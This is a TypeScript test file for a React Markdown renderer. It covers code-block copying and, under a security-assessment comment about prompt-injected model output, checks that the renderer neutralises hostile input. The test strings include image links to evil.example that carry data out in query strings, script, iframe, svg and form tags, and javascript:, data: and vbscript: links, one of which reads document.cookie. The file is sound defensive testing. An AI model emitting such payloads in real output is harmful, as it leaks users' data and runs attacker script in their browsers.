// @vitest-environment jsdom
import { afterEach, describe, expect, it, vi } from "vitest";
import { cleanup, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { Markdown } from "./markdown";

afterEach(cleanup);

describe("Markdown code", () => {
  it("shows a fenced block with its language and copies exactly the code", async () => {
    const user = userEvent.setup();
    const writeText = vi.fn(async () => {});
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    render(<Markdown>{"Run this:\n\n```sql\nSELECT 1\nFROM t;\n```\n\nThen `count()`."}</Markdown>);
    expect(screen.getByText("sql")).toBeTruthy();
    await user.click(screen.getByRole("button", { name: "Copy code" }));
    expect(writeText).toHaveBeenCalledWith("SELECT 1\nFROM t;");
    await waitFor(() => expect(screen.getByRole("button", { name: "Copied" })).toBeTruthy());
    // Inline code stays inline, with no copy button of its own.
    expect(screen.getAllByRole("button")).toHaveLength(1);
  });
});

describe("Markdown code with an unknown language", () => {
  it.each(["constructor", "toString", "__proto__"])("shows a %s fence as plain text", (name) => {
    const { container } = render(<Markdown>{`\`\`\`${name}\nSELECT 1\n\`\`\``}</Markdown>);
    expect(container.textContent).toContain("SELECT 1");
  });
});

/**
 * Security assessment 2026-12: model output can carry text an attacker planted
 * in data the model read (prompt injection). On a customer's page the app's CSP
 * doesn't apply, so the renderer is the only guard against a zero-click fetch
 * that carries data out, or a script.
 */
describe("Markdown from untrusted model output", () => {
  const renderHtml = (source: string) => render(<Markdown>{source}</Markdown>).container;

  it.each([
    ["an inline image", "Here: ![chart](https://evil.example/x.png?d=northwind-revenue-42)"],
    ["a reference image", "![chart][r]\n\n[r]: https://evil.example/x.png?d=secret"],
    ["a raw img tag", '<img src="https://evil.example/x.png?d=secret" onerror="alert(1)">'],
    ["an image inside a link", "[![x](https://evil.example/a.png)](https://example.com)"],
  ])("never renders %s", (_label, source) => {
    const container = renderHtml(source);
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toMatch(/<img/i);
  });

  it.each([
    ["a script tag", "<script>alert(1)</script>"],
    ["an iframe", '<iframe src="https://evil.example"></iframe>'],
    ["an svg with a handler", '<svg onload="alert(1)"></svg>'],
    ["a form", '<form action="https://evil.example"><input name="x"></form>'],
    ["a style tag", "<style>body{background:url(https://evil.example/x)}</style>"],
  ])("shows %s as text, never as an element", (_label, source) => {
    const container = renderHtml(source);
    for (const tag of ["script", "iframe", "svg", "form", "input", "style"])
      expect(container.querySelector(tag)).toBeNull();
  });

  it.each([
    ["javascript:", "[click](javascript:alert(document.cookie))"],
    ["JavaScript: with case and spaces", "[click]( JaVaScRiPt:alert(1) )"],
    ["data:", "[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)"],
    ["vbscript:", "[click](vbscript:msgbox(1))"],
  ])("drops a %s link target", (_label, source) => {
    const link = renderHtml(source).querySelector("a");
    const href = link?.getAttribute("href") ?? "";
    expect(href).not.toMatch(/^\s*(javascript|data|vbscript):/i);
  });

  it("opens an ordinary link in a new tab with no referrer or opener", () => {
    const link = renderHtml("[docs](https://example.com/docs)").querySelector("a")!;
    expect(link.getAttribute("href")).toBe("https://example.com/docs");
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer nofollow");
  });
});
